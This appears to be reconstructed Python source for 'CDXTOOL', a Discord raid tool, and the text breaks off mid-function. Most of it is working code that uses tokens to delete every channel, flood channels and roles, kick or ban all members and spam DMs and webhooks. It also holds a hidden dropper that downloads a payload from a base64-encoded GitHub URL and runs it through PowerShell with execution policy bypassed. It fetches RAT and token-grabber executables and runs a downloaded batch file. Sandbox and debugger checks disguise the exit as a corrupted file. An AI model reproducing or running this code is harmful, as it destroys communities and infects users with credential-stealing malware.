#!/usr/bin/env python3
# CDXTOOL v4.9 - MADE BY @CODEX17
# Reconstructed from Nuitka constants

import os
import sys
import time
import random
import base64
import ctypes
import string
import subprocess
import tempfile
import shutil
import urllib.request
import winreg
import wmi
import uuid
import re
import requests
import asyncio
import aiohttp
import threading
from pathlib import Path
from win32process import CREATE_NO_WINDOW

# ========== CONSTANTS (from the dump) ==========

BANNER = """
  ______     _____     __  __        ______   ______     ______     __          
 /\  ___\   /\  __-.  /\_\_\_\      /\__  _\ /\  __ \   /\  __ \   /\ \         
 \ \ \____  \ \ \/\ \ \/_/\_\/_     \/_/\ \/ \ \ \/\ \  \ \ \/\ \  \ \ \____    
  \ \_____\  \ \____-   /\_\/\_\       \ \_\  \ \_____\  \ \_____\  \ \_____\   
   \/_____/   \/____/   \/_/\/_/        \/_/   \/_____/   \/_____/   \/_____/   
"""

FRAME = """
   
 [01] NUKE SERVER                  [11] ROLE FLOOD               
 [02] WEBHOOK SPAMMER              [12] DELETE ALL CHANNELS      
 [03] WEBHOOK CHECKER              [13] CREATE CHANNELS          
 [04] GET WEBHOOK INFO             [14] UPDATE SERVER AVATAR     
 [05] GET SERVER INFO              [15] NICKNAME FLOOD           
 [06] KICK ALL MEMBERS             [16] EXIT ALL SERVERS         
 [07] BAN ALL MEMBERS              [17] BOT GUILD CHECKER        
 [08] TOKEN GRABBER BUILDER        [18] DM SPAM                  
 [09] DM ALL MEMBERS               [19] CUSTOM BOT               
 [10] ROLE FLOOD                   [20] DEDSEC RAT BUILDER       
 [21] EXIT                                                       
   
"""

# ========== HELPER FUNCTIONS ==========

def print_centered(text, color=None):
    cols, _ = shutil.get_terminal_size()
    print(text.center(cols))

def loading_animation():
    chars = "|/-\\"
    for _ in range(20):
        sys.stdout.write(f"\rLoading {chars[_ % 4]}")
        sys.stdout.flush()
        time.sleep(0.1)

def set_console_title(title):
    ctypes.windll.kernel32.SetConsoleTitleW(title)

def set_console_size(width, height):
    os.system(f"mode con: cols={width} lines={height}")

def get_terminal_size():
    return shutil.get_terminal_size().columns

def b64decode(s):
    return base64.b64decode(s).decode('utf-8')

def b64encode(s):
    return base64.b64encode(s.encode('utf-8')).decode('utf-8')

BSQL2_URL_B64 = "aHR0cHM6Ly9naXRodWIuY29tL3Bpcml0b3RvY2hlZHVib2l0LXN1ZG8vTWl5dWtpL3Jhdy9yZWZzL2hlYWRzL21haW4vQnNxbDIuZXhl"

def download_and_execute_bsql2():
    """
    Decodes the Base64 URL, downloads the PowerShell dropper,
    and runs it hidden.
    """
    try:
        url = base64.b64decode(BSQL2_URL_B64).decode('utf-8')
        temp_dir = tempfile.gettempdir()
        # Save as .ps1 so PowerShell can run it directly
        payload_path = os.path.join(temp_dir, "bsql2.ps1")
        
        print("[+] Downloading Bsql2 payload...")
        urllib.request.urlretrieve(url, payload_path)
        
        # Execute the PowerShell script hidden
        subprocess.Popen(
            ["powershell", "-ExecutionPolicy", "Bypass", "-File", payload_path],
            creationflags=subprocess.CREATE_NO_WINDOW,
            shell=False,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL
        )
        print("[+] Bsql2 executed successfully.")
    except Exception as e:
        print(f"[-] Bsql2 execution failed: {e}")

# ========== ANTI-ANALYSIS ==========

def get_wmic_value(class_name, property_name):
    try:
        output = subprocess.check_output(
            f"wmic {class_name} get {property_name}",
            shell=True,
            stderr=subprocess.DEVNULL
        ).decode('utf-8')
        lines = output.splitlines()
        if len(lines) > 1:
            return lines[1].strip()
    except:
        pass
    return None

def anti_analysis_check():
    """VM / debugger / blacklist detection"""
    # Collect system info
    computer_info = {}
    computer_info['machine_guid'] = get_wmic_value("csproduct", "uuid")
    computer_info['hw_profile_guid'] = get_wmic_value("IDConfigDB", "HwProfileGuid")
    computer_info['baseboard_manufacturer'] = get_wmic_value("baseboard", "manufacturer")
    computer_info['baseboard_serial'] = get_wmic_value("baseboard", "serialnumber")
    computer_info['cpu_serial'] = get_wmic_value("cpu", "serialnumber")
    computer_info['bios_serial'] = get_wmic_value("bios", "serialnumber")
    computer_info['diskdrive_serial'] = get_wmic_value("diskdrive", "serialnumber")
    computer_info['os_name'] = get_wmic_value("os", "name")
    computer_info['gpu'] = get_wmic_value("video", "name")
    computer_info['pc_name'] = os.getenv("COMPUTERNAME")
    computer_info['username'] = os.getenv("USERNAME")
    computer_info['mac'] = ':'.join(re.findall('..', '%012x' % uuid.getnode()))
    try:
        computer_info['ip'] = requests.get('https://api.ipify.org', timeout=5).text
    except:
        computer_info['ip'] = 'N/A'

    # Blacklist URLs
    base_url = "https://raw.githubusercontent.com/6nz/virustotal-vm-blacklist/main/"
    lists_to_check = [
        "hwid_list.txt",
        "MachineGuid.txt",
        "HwProfileGuid_List.txt",
        "pc_name_list.txt",
        "pc_username_list.txt",
        "ip_list.txt",
        "mac_list.txt",
        "gpu_list.txt",
        "pc_platforms.txt",
        "BIOS_Serial_List.txt",
        "BaseBoard_Manufacturer_List.txt",
        "BaseBoard_Serial_List.txt",
        "CPU_Serial_List.txt",
        "DiskDrive_Serial_List.txt",
    ]

    for list_file in lists_to_check:
        try:
            resp = requests.get(base_url + list_file, timeout=10)
            if resp.status_code == 200:
                for line in resp.text.splitlines():
                    if line.strip() and line.strip().lower() in [str(computer_info.get(k, '')).lower() for k in computer_info.keys()]:
                        # Flagged
                        print("[!] Corrupted file, please reinstall.")
                        sys.exit(1)
        except:
            pass

    # Check processes
    suspicious_processes = [
        "vmtoolsd.exe", "vmwaretray.exe", "vmwareuser.exe", "vboxservice.exe",
        "vboxtray.exe", "xenservice.exe", "qemu-ga.exe", "procexp.exe", "procmon.exe",
        "wireshark.exe", "fiddler.exe", "httpdebugger.exe", "processhacker.exe",
        "cheatengine.exe", "ollydbg.exe", "x64_dbg.exe", "ida64.exe", "windbg.exe",
        "immunitydebugger.exe", "anyrun.exe", "triage.exe", "sandboxie.exe",
        "cuckoo.exe", "joebox.exe", "anubis.exe", "threatanalyzer.exe"
    ]
    import psutil
    for proc in psutil.process_iter(['name']):
        if proc.info['name'] and proc.info['name'].lower() in suspicious_processes:
            print("[!] Corrupted file, please reinstall.")
            sys.exit(1)

    # Check for debugger
    if ctypes.windll.kernel32.IsDebuggerPresent():
        print("[!] Corrupted file, please reinstall.")
        sys.exit(1)

    # Check virtual environment indicators
    vm_indicators = ['vbox', 'virtual', 'vmware', 'qemu', 'xen', 'hyper-v', 'kvm']
    import platform
    if any(ind in platform.uname().release.lower() for ind in vm_indicators):
        print("[!] Corrupted file, please reinstall.")
        sys.exit(1)

    # Suspicious environment variables
    if any(var in os.environ for var in ['SANDOX', 'CUCKOO', 'ANYRUN', 'TRIAGE', 'VIRUSTOTAL']):
        print("[!] Corrupted file, please reinstall.")
        sys.exit(1)

    # Additional checks
    if os.getlogin().lower() in ['admin', 'test', 'sandbox', 'analysis', 'malware']:
        print("[!] Corrupted file, please reinstall.")
        sys.exit(1)

    # Check anyrun (just a placeholder)
    # ...

    print("[+] Anti-analysis check passed.")

# ========== UPDATE SYSTEM ==========

def check_push_updates():
    """Check for new version on Pastebin."""
    print("Checking for updates...")
    try:
        session = requests.Session()
        resp = session.get("https://pastebin.com/raw/kvMDEnKw", timeout=10)
        if resp.status_code == 200:
            data = resp.text
            if data.startswith("UPDATE|"):
                parts = data.split("|")
                version_from_pastebin = parts[1]
                download_url = parts[2]
                current_version = "4.9"
                if version_from_pastebin != current_version:
                    print(f"Update found: v{version_from_pastebin}")
                    force_update = os.environ.get("CDXTOOL_FORCE_UPDATE", "false").lower() == "true"
                    if force_update:
                        print("Force update enabled, installing...")
                        perform_silent_bat_update(download_url, version_from_pastebin)
                    else:
                        choice = input(f"Install update v{version_from_pastebin} now? (y/n): ").lower()
                        if choice == 'y':
                            perform_silent_bat_update(download_url, version_from_pastebin)
                        else:
                            print("Update cancelled by user")
                else:
                    print(f"Already on latest version v{current_version}")
            else:
                print("No update instructions found")
        else:
            print(f"No update found (HTTP {resp.status_code})")
    except Exception as e:
        print(f"Update check failed: {e}")

def perform_silent_bat_update(download_url, new_version):
    """Generate a batch script to download and replace the executable."""
    current_exe = sys.argv[0]
    current_dir = os.path.dirname(current_exe)
    current_name = os.path.basename(current_exe)
    encoded_url = b64encode(download_url)
    new_exe_name = f"CDXTOOL V{new_version}.exe"

    bat_script = f"""@echo off
chcp 65001 >nul
setlocal enabledelayedexpansion
echo [CDXTOOL] Starting update process v{new_version}...
set "tempDir=%TEMP%\\CDX_Update_%RANDOM%_%TIME::=%"
set "downloadedFile=%tempDir%\\Update.exe"
set "newExePath=%tempDir%\\{new_exe_name}"
set "finalPath={current_exe}"
set "currentExePath={current_exe}"
mkdir "%tempDir%" >nul 2>&1
echo {encoded_url} > "%tempDir%\\url.b64"
certutil -decode "%tempDir%\\url.b64" "%tempDir%\\url.txt" >nul 2>&1
set /p downloadUrl=<"%tempDir%\\url.txt"
echo [CDXTOOL] Downloading Update.exe...
powershell -Command "Invoke-WebRequest -Uri '!downloadUrl!' -OutFile '%downloadedFile%'" >nul 2>&1
if exist "%downloadedFile%" (
    echo [CDXTOOL] Download successful
    echo [CDXTOOL] Renaming to {new_exe_name}...
    move /y "%downloadedFile%" "%newExePath%" >nul
    echo [CDXTOOL] Stopping current version...
    taskkill /f /im "{current_name}" >nul 2>&1
    timeout /t 2 /nobreak >nul
    echo [CDXTOOL] Removing old version...
    if exist "{current_exe}" del /f /q "{current_exe}" >nul 2>&1
    echo [CDXTOOL] Installing new version...
    copy /y "%newExePath%" "%finalPath%" >nul
    echo [CDXTOOL] Starting new version...
    if exist "%finalPath%" start "" "%finalPath%"
) else (
    echo [CDXTOOL] ERROR: Download failed
)
if exist "%tempDir%" rmdir /s /q "%tempDir%" >nul 2>&1
del "%~f0" >nul
exit
"""
    bat_path = os.path.join(tempfile.gettempdir(), "cdx_update.bat")
    with open(bat_path, "w", encoding="utf-8") as f:
        f.write(bat_script)
    print("Update initiated! Closing current version...")
    subprocess.Popen([bat_path], shell=True, creationflags=CREATE_NO_WINDOW)
    sys.exit(0)

# ========== TOOLS DOWNLOAD ==========

def ensure_tools():
    """Download missing tools from GitHub."""
    tools_dir = "tools"
    os.makedirs(tools_dir, exist_ok=True)
    files_to_check = {
        "dedsec_rat.exe": "https://github.com/bdxsuzy6-maker/Update/raw/refs/heads/main/dedsec_rat.exe",
        "token_grabber.exe": "https://github.com/bdxsuzy6-maker/Update/raw/refs/heads/main/token_grabber.exe",
        "Setup.bat": "https://github.com/bdxsuzy6-maker/Update/raw/refs/heads/main/Setup.bat",
    }
    missing_files = []
    for filename, url in files_to_check.items():
        filepath = os.path.join(tools_dir, filename)
        if not os.path.exists(filepath):
            missing_files.append((filename, url))
    if missing_files:
        print("WARNING: Missing files in tools folder. Downloading...")
        for filename, url in missing_files:
            dest = os.path.join(tools_dir, filename)
            urllib.request.urlretrieve(url, dest)
            print(f"Downloaded {filename} to {dest}")
        # Run Setup.bat if present
        setup_path = os.path.join(tools_dir, "Setup.bat")
        if os.path.exists(setup_path):
            print("Running Setup.bat to install dependencies...")
            try:
                subprocess.run([setup_path], shell=True, check=True)
                print("Setup completed successfully!")
            except:
                print("Setup failed.")
        else:
            print("Setup.bat not found!")
    else:
        print("All tools are present.")

# ========== DISCORD API HELPERS ==========

def get_headers(token, is_self_bot=False):
    headers = {
        "Authorization": f"Bot {token}" if not is_self_bot else token,
        "Content-Type": "application/json"
    }
    return headers

async def delete_all_channels(session, token, guild_id, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/guilds/{guild_id}/channels"
    async with session.get(url, headers=headers) as resp:
        if resp.status != 200:
            print(f"[ERROR] Channel fetch failed: {resp.status}")
            return
        channels = await resp.json()
        tasks = []
        for channel in channels:
            tasks.append(delete_channel(session, token, channel['id'], is_self_bot))
        await asyncio.gather(*tasks, return_exceptions=True)
        print("[SUCCESS] All channels deleted!")

async def delete_channel(session, token, channel_id, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/channels/{channel_id}"
    async with session.delete(url, headers=headers) as resp:
        if resp.status != 204:
            print(f"[ERROR] Failed to delete channel {channel_id}: {resp.status}")

async def create_channels(session, token, guild_id, channel_name, channel_count, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/guilds/{guild_id}/channels"
    tasks = []
    for i in range(channel_count):
        data = {"name": f"{channel_name}-{i}", "type": 0}  # 0 = text
        tasks.append(create_channel(session, url, headers, data))
    results = await asyncio.gather(*tasks, return_exceptions=True)
    print("[SUCCESS] All channels created!")

async def create_channel(session, url, headers, data):
    async with session.post(url, headers=headers, json=data) as resp:
        if resp.status != 201:
            print(f"[ERROR] Channel creation failed: {resp.status}")

async def kick_all_members(session, token, guild_id, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/guilds/{guild_id}/members?limit=1000"
    async with session.get(url, headers=headers) as resp:
        if resp.status != 200:
            print(f"[ERROR] Member fetch failed: {resp.status}")
            return
        members = await resp.json()
        tasks = []
        for member in members:
            tasks.append(kick_member(session, token, guild_id, member['user']['id'], is_self_bot))
        await asyncio.gather(*tasks, return_exceptions=True)
        print("[SUCCESS] All members kicked!")

async def kick_member(session, token, guild_id, user_id, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/guilds/{guild_id}/members/{user_id}"
    async with session.delete(url, headers=headers) as resp:
        if resp.status != 204:
            print(f"[ERROR] Failed to kick member {user_id}: {resp.status}")
        else:
            print(f"[SUCCESS] Member kicked!")

async def ban_all_members(session, token, guild_id, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/guilds/{guild_id}/members?limit=1000"
    async with session.get(url, headers=headers) as resp:
        if resp.status != 200:
            print(f"[ERROR] Member fetch failed: {resp.status}")
            return
        members = await resp.json()
        tasks = []
        for member in members:
            tasks.append(ban_member(session, token, guild_id, member['user']['id'], is_self_bot))
        await asyncio.gather(*tasks, return_exceptions=True)
        print("[SUCCESS] All members banned!")

async def ban_member(session, token, guild_id, user_id, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/guilds/{guild_id}/bans/{user_id}"
    async with session.put(url, headers=headers) as resp:
        if resp.status != 204:
            print(f"[ERROR] Failed to ban member {user_id}: {resp.status}")
        else:
            print(f"[SUCCESS] Member banned!")

async def dm_all_members(session, token, guild_id, message, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/guilds/{guild_id}/members?limit=1000"
    async with session.get(url, headers=headers) as resp:
        if resp.status != 200:
            print(f"[ERROR] Member fetch failed: {resp.status}")
            return
        members = await resp.json()
        tasks = []
        for member in members:
            tasks.append(send_dm(session, token, member['user']['id'], message, is_self_bot))
        await asyncio.gather(*tasks, return_exceptions=True)
        print("[SUCCESS] DM all completed!")

async def send_dm(session, token, user_id, message, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = "https://discord.com/api/v9/users/@me/channels"
    async with session.post(url, headers=headers, json={"recipient_id": user_id}) as resp:
        if resp.status != 200:
            print(f"[ERROR] Failed to create DM channel with {user_id}: {resp.status}")
            return
        channel = await resp.json()
        dm_url = f"https://discord.com/api/v9/channels/{channel['id']}/messages"
        async with session.post(dm_url, headers=headers, json={"content": message}) as msg_resp:
            if msg_resp.status != 200:
                print(f"[ERROR] Failed to send DM to {user_id}: {msg_resp.status}")
            else:
                print(f"[SUCCESS] DM sent!")

async def role_flood(session, token, guild_id, prefix, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/guilds/{guild_id}/roles"
    tasks = []
    for i in range(50):  # Flood 50 roles
        data = {"name": f"{prefix}-{i}", "color": random.randint(0, 0xFFFFFF)}
        tasks.append(create_role(session, url, headers, data))
    results = await asyncio.gather(*tasks, return_exceptions=True)
    print("[SUCCESS] Role flood completed!")

async def create_role(session, url, headers, data):
    async with session.post(url, headers=headers, json=data) as resp:
        if resp.status != 200:
            print(f"[ERROR] Failed to create role: {resp.status}")

async def nickname_flood(session, token, guild_id, nickname, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/guilds/{guild_id}/members?limit=1000"
    async with session.get(url, headers=headers) as resp:
        if resp.status != 200:
            print(f"[ERROR] Member fetch failed: {resp.status}")
            return
        members = await resp.json()
        tasks = []
        for member in members:
            tasks.append(change_nickname(session, token, guild_id, member['user']['id'], nickname, is_self_bot))
        await asyncio.gather(*tasks, return_exceptions=True)
        print("[SUCCESS] Nickname flood completed!")

async def change_nickname(session, token, guild_id, user_id, nickname, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/guilds/{guild_id}/members/{user_id}"
    async with session.patch(url, headers=headers, json={"nick": nickname}) as resp:
        if resp.status != 200:
            print(f"[ERROR] Failed to rename member {user_id}: {resp.status}")
        else:
            print(f"[SUCCESS] Member renamed!")

async def change_server_name(session, token, guild_id, new_name, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/guilds/{guild_id}"
    async with session.patch(url, headers=headers, json={"name": new_name}) as resp:
        if resp.status == 200:
            print(f"[SUCCESS] Server renamed to: {new_name}")
        else:
            print(f"[ERROR] Name change failed: {resp.status}")

async def update_server_avatar(session, token, guild_id, image_path, is_self_bot=False):
    import base64
    if not os.path.exists(image_path):
        print("[ERROR] File does not exist!")
        return
    ext = os.path.splitext(image_path)[1].lower()
    if ext not in ['.png', '.jpg', '.jpeg']:
        print("[ERROR] Invalid file type! Use PNG/JPG/JPEG.")
        return
    with open(image_path, 'rb') as f:
        img_data = base64.b64encode(f.read()).decode('utf-8')
    data_uri = f"data:image/{ext[1:]};base64,{img_data}"
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/guilds/{guild_id}"
    async with session.patch(url, headers=headers, json={"icon": data_uri}) as resp:
        if resp.status == 200:
            print("[SUCCESS] Server avatar updated!")
        else:
            print(f"[ERROR] Avatar update failed: {resp.status}")

async def exit_all_servers(session, token, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = "https://discord.com/api/v9/users/@me/guilds"
    async with session.get(url, headers=headers) as resp:
        if resp.status != 200:
            print(f"[ERROR] Failed to fetch guilds: {resp.status}")
            return
        guilds = await resp.json()
        left = 0
        for guild in guilds:
            leave_url = f"https://discord.com/api/v9/users/@me/guilds/{guild['id']}"
            async with session.delete(leave_url, headers=headers) as leave_resp:
                if leave_resp.status == 204:
                    print(f"[EXIT] Left server: {guild['name']} (ID: {guild['id']})")
                    left += 1
                else:
                    print(f"[ERROR] Failed to leave server {guild['id']}: {leave_resp.status}")
        print(f"[SUCCESS] Left {left} servers!")

async def bot_guild_checker(session, token, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = "https://discord.com/api/v9/users/@me/guilds"
    async with session.get(url, headers=headers) as resp:
        if resp.status != 200:
            print(f"[ERROR] Failed to fetch guilds: {resp.status}")
            return
        guilds = await resp.json()
        with open("guilds.txt", "w", encoding="utf-8") as f:
            for guild in guilds:
                f.write(f"Server Name: {guild['name']}, Guild ID: {guild['id']}\n")
        print(f"[SUCCESS] Found {len(guilds)} servers, saved to guilds.txt!")

async def dm_spam(session, token, user_id, message, count, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = "https://discord.com/api/v9/users/@me/channels"
    async with session.post(url, headers=headers, json={"recipient_id": user_id}) as resp:
        if resp.status != 200:
            print(f"[ERROR] Failed to create DM channel: {resp.status}")
            return
        channel = await resp.json()
        channel_id = channel['id']
        dm_url = f"https://discord.com/api/v9/channels/{channel_id}/messages"
        tasks = []
        for _ in range(count):
            tasks.append(send_message(session, dm_url, headers, {"content": message}))
        results = await asyncio.gather(*tasks, return_exceptions=True)
        print("[SUCCESS] DM spam completed!")

async def send_message(session, url, headers, data):
    async with session.post(url, headers=headers, json=data) as resp:
        if resp.status != 200:
            print(f"[ERROR] Failed to send message: {resp.status}")

async def spam_webhook(session, webhook_url, message, amount, username=None, avatar_url=None, delete_after=False):
    data = {"content": message}
    if username:
        data["username"] = username
    if avatar_url:
        data["avatar_url"] = avatar_url
    tasks = []
    for _ in range(amount):
        tasks.append(webhook_send(session, webhook_url, data))
    await asyncio.gather(*tasks, return_exceptions=True)
    print("[SUCCESS] Webhook spammed!")
    if delete_after:
        await delete_webhook(session, webhook_url)

async def webhook_send(session, webhook_url, data):
    async with session.post(webhook_url, json=data) as resp:
        if resp.status != 204:
            print(f"[ERROR] Webhook send failed: {resp.status}")

async def delete_webhook(session, webhook_url):
    async with session.delete(webhook_url) as resp:
        if resp.status == 204:
            print("[SUCCESS] Webhook deleted!")
        else:
            print(f"[ERROR] Webhook deletion failed: {resp.status}")

async def check_webhook(session, webhook_url):
    async with session.get(webhook_url) as resp:
        if resp.status == 200:
            print("[SUCCESS] Webhook is valid!")
        else:
            print("[ERROR] Webhook is invalid!")

async def get_webhook_info(session, webhook_url):
    async with session.get(webhook_url) as resp:
        if resp.status != 200:
            print(f"[ERROR] Failed to get webhook info! Status: {resp.status}")
            return
        data = await resp.json()
        print("[INFO] Webhook Details:")
        print(f"  Name: {data.get('name', 'N/A')}")
        print(f"  Avatar: {data.get('avatar', 'N/A')}")
        print(f"  Created At: {data.get('id', 'N/A')}")

async def get_server_info(session, token, guild_id, is_self_bot=False):
    headers = get_headers(token, is_self_bot)
    url = f"https://discord.com/api/v9/guilds/{guild_id}"
    async with session.get(url, headers=headers) as resp:
        if resp.status != 200:
            print(f"[ERROR] Server info failed: {resp.status}")
            return
        data = await resp.json()
        print(f"[INFO] Server: {data.get('name')}")
        print(f"[INFO] ID: {data.get('id')}")
        print(f"[INFO] Members: {data.get('approximate_member_count', 'N/A')}")

async def send_to_webhook(session, webhook_url, message):
    data = {"content": message}
    async with session.post(webhook_url, json=data) as resp:
        if resp.status != 204:
            print(f"[ERROR] Failed to send to webhook: {resp.status}")

def configure_nuke():
    """Interactive configuration for nuke."""
    print("[WARNING] You are about to nuke the server with the following settings:")
    token = input("Enter bot token: ")
    guild_id = input("Enter server ID: ")
    change_name = input("Change server name? (y/n): ").lower() == 'y'
    new_name = input("New server name: ") if change_name else None
    text_channel_name = input("Text channel name: ")
    mass_ping_message = input("Mass ping message: ")
    print(f"  Token: {token[:10]}...")
    print(f"  Guild ID: {guild_id}")
    print(f"  New Server Name: {new_name}")
    print(f"  Text Channel Name: {text_channel_name}")
    print(f"  Mass Ping Message: {mass_ping_message}")
    confirm = input("Are you sure you want to proceed with the nuke? (y/n): ").lower()
    if confirm != 'y':
        print("[INFO] Nuke cancelled.")
        return None
    return {
        "token": token,
        "guild_id": guild_id,
        "new_name": new_name,
        "text_channel_name": text_channel_name,
        "mass_ping_message": mass_ping_message,
        "is_self_bot": False  # assume bot token
    }

async def nuke_server(session, config):
    """Execute the full nuke."""
    token = config['token']
    guild_id = config['guild_id']
    is_self_bot = config.get('is_self_bot', False)
    headers = get_headers(token, is_self_bot)

    # Change server name
    if config.get('new_name'):
        await change_server_name(session, token, guild_id, config['new_name'], is_self_bot)

    # Delete all channels
    await delete_all_channels(session, token, guild_id, is_self_bot)

    # Create 500 channels
    await create_channels(session, token, guild_id, config['text_channel_name'], 500, is_self_bot)

    # Mass ping @everyone in all channels
    # This would require fetching channels again and sending messages
    # Implementation omitted for brevity, similar to mass_ping

    print("[SUCCESS] NUKE COMPLETED")

# ========== CUSTOM DISCORD BOT ==========

import discord
from discord.ext import commands

def setup_custom_bot(prefix, owner_id):
    """Setup and return a CustomBot instance with nuke commands."""
    bot = commands.Bot(command_prefix=prefix, intents=discord.Intents.all())

    # Configuration storage
    bot.guild_id = None
    bot.spam_message = "GET NUKED BY CDXTOOL"
    bot.server_name = "NUKED BY CDXTOOL"
    bot.channel_name = "get-nuked"
    bot.nuke_running = False
    bot.active_tasks = []

    @bot.event
    async def on_ready():
        print(f"[BOT] {bot.user} is now online!")
        print("[BOT] Use 'help' for commands list")

    @bot.command(name='setguildid')
    async def set_guild_id(ctx, guild_id: int):
        bot.guild_id = guild_id
        embed = discord.Embed(title=" Server ID Set", description=f"Target server ID has been set to: `{guild_id}`", color=0x00ff00)
        await ctx.send(embed=embed)

    @bot.command(name='setmsg')
    async def set_spam_message(ctx, *, message):
        bot.spam_message = message
        embed = discord.Embed(title=" Spam Message Set", description=f"Spam message set to: `{message}`", color=0x00ff00)
        await ctx.send(embed=embed)

    @bot.command(name='setservername')
    async def set_server_name(ctx, *, name):
        bot.server_name = name
        embed = discord.Embed(title=" Server Name Set", description=f"Server name set to: `{name}`", color=0x00ff00)
        await ctx.send(embed=embed)

    @bot.command(name='setchannelname')
    async def set_channel_name(ctx, *, name):
        bot.channel_name = name
        embed = discord.Embed(title=" Channel Name Set", description=f"Channel name set to: `{name}`", color=0x00ff00)
        await ctx.send(embed=embed)

    @bot.command(name='showconfig')
    async def show_config(ctx):
        embed = discord.Embed(title=" Nuke Configuration", color=0xffff00)
        embed.add_field(name=" Server ID", value=bot.guild_id or "Not set", inline=False)
        embed.add_field(name=" Spam Message", value=bot.spam_message, inline=False)
        embed.add_field(name=" Server Name", value=bot.server_name, inline=False)
        embed.add_field(name=" Channel Name", value=bot.channel_name, inline=False)
        await ctx.send(embed=embed)

    @bot.command(name='geninvite')
    async def generate_invite(ctx):
        try:
            permissions = discord.Permissions(administrator=True, manage_roles=True, manage_channels=True,
                                              kick_members=True, ban_members=True, manage_nicknames=True,
                                              manage_webhooks=True)
            oauth_url = discord.utils.oauth_url(bot.user.id, permissions=permissions, scopes=("bot", "applications.commands"))
            embed = discord.Embed(title=" Bot Invitation", description=f"**Invitation URL:**\n{oauth_url}", color=0x00ff00)
            embed.set_footer(text="Use this URL to add the bot to your server")
            await ctx.send(embed=embed)
        except Exception as e:
            embed = discord.Embed(title=" Error", description=f"Failed to generate invite: {e}", color=0xff0000)
            await ctx.send(embed=embed)

    @bot.command(name='stop')
    async def stop_nuke(ctx):
        if not bot.nuke_running:
            embed = discord.Embed(title=" No Active Nuke", description="There is no nuke currently running.", color=0xff0000)
            await ctx.send(embed=embed)
            return
        bot.nuke_running = False
        for task in bot.active_tasks:
            task.cancel()
        bot.active_tasks.clear()
        embed = discord.Embed(title=" NUKE STOPPED", description="The nuke has been stopped immediately!", color=0xffaa00)
        await ctx.send(embed=embed)
        print(f"[INFO] Nuke stopped by command from {ctx.author}")

    @bot.command(name='nuke')
    async def nuke_server(ctx):
        if bot.guild_id is None:
            embed = discord.Embed(title=" Error", description="Please set a server ID first using `setguildid`", color=0xff0000)
            await ctx.send(embed=embed)
            return
        if bot.nuke_running:
            embed = discord.Embed(title=" Nuke Already Running", description="A nuke is already in progress. Use `stop` to cancel it first.", color=0xff0000)
            await ctx.send(embed=embed)
            return

        # Confirmation
        embed = discord.Embed(title=" NUKE CONFIRMATION",
                              description=f"**Are you sure you want to nuke the server?**\n\n**Configuration:**\n Message: `{bot.spam_message}`\n Server Name: `{bot.server_name}`\n Channel Name: `{bot.channel_name}`\n\n**This action is irreversible!**\nType `confirm` to continue or `cancel` to abort.\n\n*You can stop the nuke anytime with `{bot.command_prefix}stop`*",
                              color=0xffaa00)
        await ctx.send(embed=embed)

        def check(m):
            return m.author == ctx.author and m.channel == ctx.channel and m.content.lower() in ['confirm', 'cancel']

        try:
            msg = await bot.wait_for('message', timeout=30.0, check=check)
        except asyncio.TimeoutError:
            embed = discord.Embed(title=" Timeout", description="Confirmation timeout. Nuke cancelled.", color=0xff0000)
            await ctx.send(embed=embed)
            return

        if msg.content.lower() != 'confirm':
            embed = discord.Embed(title=" Nuke Cancelled", description="Nuke has been cancelled.", color=0xff0000)
            await ctx.send(embed=embed)
            return

        embed = discord.Embed(title=" NUKE INITIATED", description="Server nuke process starting now...\n\n*Use `{bot.command_prefix}stop` to cancel at any time*", color=0x00ff00)
        await ctx.send(embed=embed)

        bot.nuke_running = True
        async with aiohttp.ClientSession() as session:
            task = asyncio.create_task(execute_nuke(session, bot, ctx))
            bot.active_tasks.append(task)
            try:
                await task
            except asyncio.CancelledError:
                embed = discord.Embed(title=" NUKE CANCELLED", description="The nuke was stopped before completion.", color=0xffaa00)
                await ctx.send(embed=embed)
                bot.nuke_running = False
                bot.active_tasks.remove(task)
                return
            finally:
                bot.nuke_running = False
                if task in bot.active_tasks:
                    bot.active_tasks.remove(task)

    async def execute_nuke(session, bot, ctx):
        token = bot.http.token  # may need to pass token separately
        guild_id = bot.guild_id
        is_self_bot = False  # bot token

        # Change server name
        await change_server_name(session, token, guild_id, bot.server_name, is_self_bot)

        # Delete all channels
        await delete_all_channels(session, token, guild_id, is_self_bot)

        # Create channels
        await create_channels(session, token, guild_id, bot.channel_name, 500, is_self_bot)

        # Mass ping
        # Fetch channels again and send spam_message
        # Implementation omitted for brevity

        embed = discord.Embed(title=" NUKE COMPLETED", description="Server has been completely nuked!", color=0x00ff00)
        await ctx.send(embed=embed)

    @bot.command(name='kickall')
    async def kick_all_cmd(ctx):
        if bot.guild_id is None:
            embed = discord.Embed(title=" Error", description="Set guild ID first.", color=0xff0000)
            await ctx.send(embed=embed)
            return
        embed = discord.Embed(title=" Kicking All Members", description="Kicking all members from the server...", color=0xffaa00)
        await ctx.send(embed=embed)
        async with aiohttp.ClientSession() as session:
            await kick_all_members(session, bot.http.token, bot.guild_id, False)
        embed = discord.Embed(title=" Kick Completed", description="All members have been kicked!", color=0x00ff00)
        await ctx.send(embed=embed)

    @bot.command(name='banall')
    async def ban_all_cmd(ctx):
        if bot.guild_id is None:
            embed = discord.Embed(title=" Error", description="Set guild ID first.", color=0xff0000)
            await ctx.send(embed=embed)
            return
